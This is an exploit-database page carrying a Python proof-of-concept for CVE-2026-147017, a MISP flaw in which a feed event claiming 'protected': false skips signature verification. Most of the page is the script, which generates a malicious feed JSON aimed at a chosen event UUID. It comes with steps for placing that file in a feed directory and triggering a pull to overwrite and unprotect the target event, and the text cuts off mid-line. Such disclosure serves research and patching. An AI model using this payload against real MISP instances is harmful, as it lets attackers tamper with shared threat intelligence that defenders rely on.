---
title: MISP <  2.5.54 - Protected Event Integrity Bypass via Feed
url: https://cxsecurity.com/issue/WLB-2026120003
source: CXSECURITY Database RSS Feed - CXSecurity.com
date: 2026-12-15
fetch_date: 2026-12-16T13:04:00.694953
---

# MISP <  2.5.54 - Protected Event Integrity Bypass via Feed

[![Home Page](https://cert.cx/cxstatic/images/12018/cxseci.png)](https://cxsecurity.com/)

* [Home](https://cxsecurity.com/)
* Bugtraq
  + [Full List](https://cxsecurity.com/wlb/)
  + [Only Bugs](https://cxsecurity.com/bugs/)
  + [Only Tricks](https://cxsecurity.com/tricks/)
  + [Only Exploits](https://cxsecurity.com/exploit/)
  + [Only Dorks](https://cxsecurity.com/dorks/)
  + [Only CVE](https://cxsecurity.com/cvelist/)
  + [Only CWE](https://cxsecurity.com/cwelist/)
  + [Fake Notes](https://cxsecurity.com/bogus/)
  + [Ranking](https://cxsecurity.com/best/1/)
* CVEMAP
  + [Full List](https://cxsecurity.com/cvemap/)
  + [Show Vendors](https://cxsecurity.com/cvevendors/)
  + [Show Products](https://cxsecurity.com/cveproducts/)
  + [CWE Dictionary](https://cxsecurity.com/allcwe/)
  + [Check CVE Id](https://cxsecurity.com/cve/)
  + [Check CWE Id](https://cxsecurity.com/cwe/)
* Search
  + [Bugtraq](https://cxsecurity.com/search/)
  + [CVEMAP](https://cxsecurity.com/search/cve/)
  + [By author](https://cxsecurity.com/search/author/)
  + [CVE Id](https://cxsecurity.com/cve/)
  + [CWE Id](https://cxsecurity.com/cwe/)
  + [By vendors](https://cxsecurity.com/cvevendors/)
  + [By products](https://cxsecurity.com/cveproducts/)
* RSS
  + [Bugtraq](https://cxsecurity.com/wlb/rss/all/)
  + [CVEMAP](https://cxsecurity.com/cverss/fullmap/)
  + [CVE Products](https://cxsecurity.com/cveproducts/)
  + [Bugs](https://cxsecurity.com/wlb/rss/vulnerabilities/)
  + [Exploits](https://cxsecurity.com/wlb/rss/exploit/)
  + [Dorks](https://cxsecurity.com/wlb/rss/dorks/)
* More
  + [cIFrex](http://cifrex.org/)
  + [Facebook](https://www.facebook.com/cxsec)
  + [Twitter](https://twitter.com/cxsecurity)
  + [Donate](https://cxsecurity.com/donate/)
  + [About](https://cxsecurity.com/wlb/about/)

* [Submit](https://cxsecurity.com/wlb/add/)

|  |  |  |  |
| --- | --- | --- | --- |
|  |  | |  | | --- | | **MISP < 2.5.54 - Protected Event Integrity Bypass via Feed** **2026.12.15**  Credit:  **[Mohammed Idrees Banyamer](https://cxsecurity.com/author/Mohammed%2BIdrees%2BBanyamer/1/)**  Risk: **Medium**  Local: **No**  Remote: ****Yes****  CVE: **[CVE-2026-147017](https://cxsecurity.com/cveshow/CVE-2026-147017/ "Click to see CVE-2026-147017")**  CWE: **[CWE-345 Insufficient Verification of Data Authenticity, CWE-863 Incorrect Authorization](https://cxsecurity.com/cwe/CWE-345%20Insufficient%20Verification%20of%20Data%20Authenticity%2C%20CWE-863%20Incorrect%20Authorization "Click to see CWE-345 Insufficient Verification of Data Authenticity, CWE-863 Incorrect Authorization")** | |

#!/usr/bin/env python3
# Exploit Title: MISP < 2.5.54 - Protected Event Integrity Bypass via Feed
# CVE: CVE-2026-147017
# Date: 2026-12-08
# Exploit Author: Mohammed Idrees Banyamer
# Author Country: Jordan
# Instagram: @banyamer\_security
# Author GitHub: https://github.com/mbanyamer
# Author Blog: https://banyamersecurity.com/blog/
# Vendor Homepage: https://www.misp-project.org
# Software Link: https://github.com/MISP/MISP
# Affected: MISP < 2.5.54
# Tested on: Conceptual / Lab (MISP feed processing logic)
# Category: Remote / Integrity Bypass
# Platform: Linux (MISP)
# Exploit Type: Proof of Concept
# CVSS: 9.2 (CRITICAL)
# Description:
# MISP trusted the "protected" flag from an incoming feed copy instead of
# checking the local event state. A feed delivering an event with the same
# UUID but "protected": false skipped the cryptographic signature check,
# allowing overwrite of a locally protected event and removal of its
# protection flag.
# Fixed in: MISP 2.5.54 (commit d37e85f0bab4a6060847e698a73a9556b574213f)
# Usage:
# python3 exploit.py
#
# Examples:
# python3 exploit.py
# python3 exploit.py --uuid 2c4c2a1b-7b52-4a41-9d6f-0a6cbb1e5f10 --outdir ./feed
#
# Notes:
# • This is a standalone feed payload generator + logic demonstration.
# • Place the generated .json into a directory that a vulnerable MISP
# instance is configured to pull as a feed, then trigger a feed fetch.
# • No signature (.asc) is provided on purpose — the vulnerable code path
# skips the check when the feed copy claims unprotected.
#
# How to Use
#
# Step 1:
# Save as exploit.py and run with Python 3.
#
# Step 2:
# Copy the generated JSON into a MISP local/HTTP feed directory and pull.
# Observe that a previously protected local event with the same UUID is
# overwritten and left unprotected.
import argparse
import json
import os
import sys
from datetime import datetime, timezone
def banner():
print(r"""
╔██████╗ █████╗ ███╗ ██╗██╗ ██╗ █████╗ ███╗ ███╗███████╗██████╗╗
║██╔══██╗██╔══██╗████╗ ██║╚██╗ ██╔╝██╔══██╗████╗ ████║██╔════╝██╔══██║
║██████╔╝███████║██╔██╗ ██║ ╚████╔╝ ███████║██╔████╔██║█████╗ ███████╔╝
║██╔══██╗██╔══██║██║╚██╗██║ ╚██╔╝ ██╔══██║██║╚██╔╝██║██╔══╝ ██╔══██╗
║██████╔╝██║ ██║██║ ╚████║ ██║ ██║ ██║██║ ╚═╝ ██║███████╗██║ ██║
╚═════╝ ╚═╝ ╚═╝╚═╝ ╚═══╝ ╚═╝ ╚═╝ ╚═╝╚═╝ ╚═╝╚══════╝╚═╝ ╚═╝
╔═╗ Banyamer Security ╔═╗
║ ║ CVE-2026-147017 | MISP Feed PoC ║ ║
╚═╝ ╚═╝
""")
def build\_malicious\_event(uuid: str, info: str = None) -> dict:
"""Build a feed event copy that claims to be unprotected."""
if info is None:
info = "CVE-2026-147017 PoC – unprotected overwrite via feed"
now = datetime.now(timezone.utc)
ts = str(int(now.timestamp()))
event = {
"Event": {
"uuid": uuid,
"info": info,
"date": now.strftime("%Y-%m-%d"),
"timestamp": ts,
"distribution": "0",
"protected": False, # <-- critical: claims unprotected
"Orgc": {
"name": "Banyamer Security PoC",
"uuid": "55172297-0240-5b08-b452-b0466a829b1e"
},
"Attribute": [
{
"type": "text",
"category": "Other",
"to\_ids": False,
"value": "Injected by feed without cryptographic signature (CVE-2026-147017)"
},
{
"type": "comment",
"category": "Other",
"to\_ids": False,
"value": "Local protected flag should have forced a signature check – it did not."
}
]
}
}
return event
def demonstrate\_vulnerable\_logic(feed\_copy: dict, local\_is\_protected: bool):
"""
Models the pre-2.5.54 decision:
if (!empty($data['Event']['protected'])) { require signature }
vs the fixed decision that also checks local state.
"""
print("[\*] === Vulnerable decision model (pre-2.5.54) ===")
feed\_protected = bool(feed\_copy.get("Event", {}).get("protected"))
print(f" feed\_copy.protected = {feed\_protected}")
print(f" local\_event.protected = {local\_is\_protected}")
# Vulnerable path
if feed\_protected:
print(" [VULN] Signature check REQUIRED (feed claimed protected)")
signature\_required = True
else:
print(" [VULN] Signature check SKIPPED (feed claimed unprotected)")
signature\_required = False
if not signature\_required and local\_is\_protected:
print(" [!] RESULT: Local protected event can be overwritten & unprotected")
print(" [!] IMPACT: Integrity of protected event is broken")
else:
print(" [\*] RESULT: No bypass in this combination")
print()
print("[\*] === Fixed decision model (2.5.54+) ===")
# Fixed: require signature if feed claims protected OR local is protected
if feed\_protected or local\_is\_protected:
print(" [FIXED] Signature check REQUIRED (local or feed protected)")
else:
print(" [FIXED] Signature check not required")
def main():
parser = argparse.ArgumentParser(
description="CVE-2026-147017 PoC – MISP Protected Event Feed Bypass"
)
parser.add\_argument(
"--uuid",
default="2c4c2a1b-7b52-4a41-9d6f-0a6cbb1e5f10",
help="UUID of the local protected event to target (default: example UUID)"
)
parser.add\_argument(
"--outdir",
default=".",
help="Directory to write the malicious feed JSON (default: current dir)"
)
parser.add\_argument(
"--info",
default=None,
help="Custom Event.info string"
)
parser.add\_argument(
"--local-protected",
action="store\_true",
default=True,
help="Simulate that a local event with this UUID is protected (default: True)"
)
parser.add\_argument(
"--no-demo",
action="store\_true",
help="Skip the vulnerable/fixed logic demonstration"
)
args = parser.parse\_args()
banner()
print(f"[\*] Target UUID : {args.uuid}")
print(f"[\*] Output directory : {args.outdir}")
print(f"[\*] Simulate loca...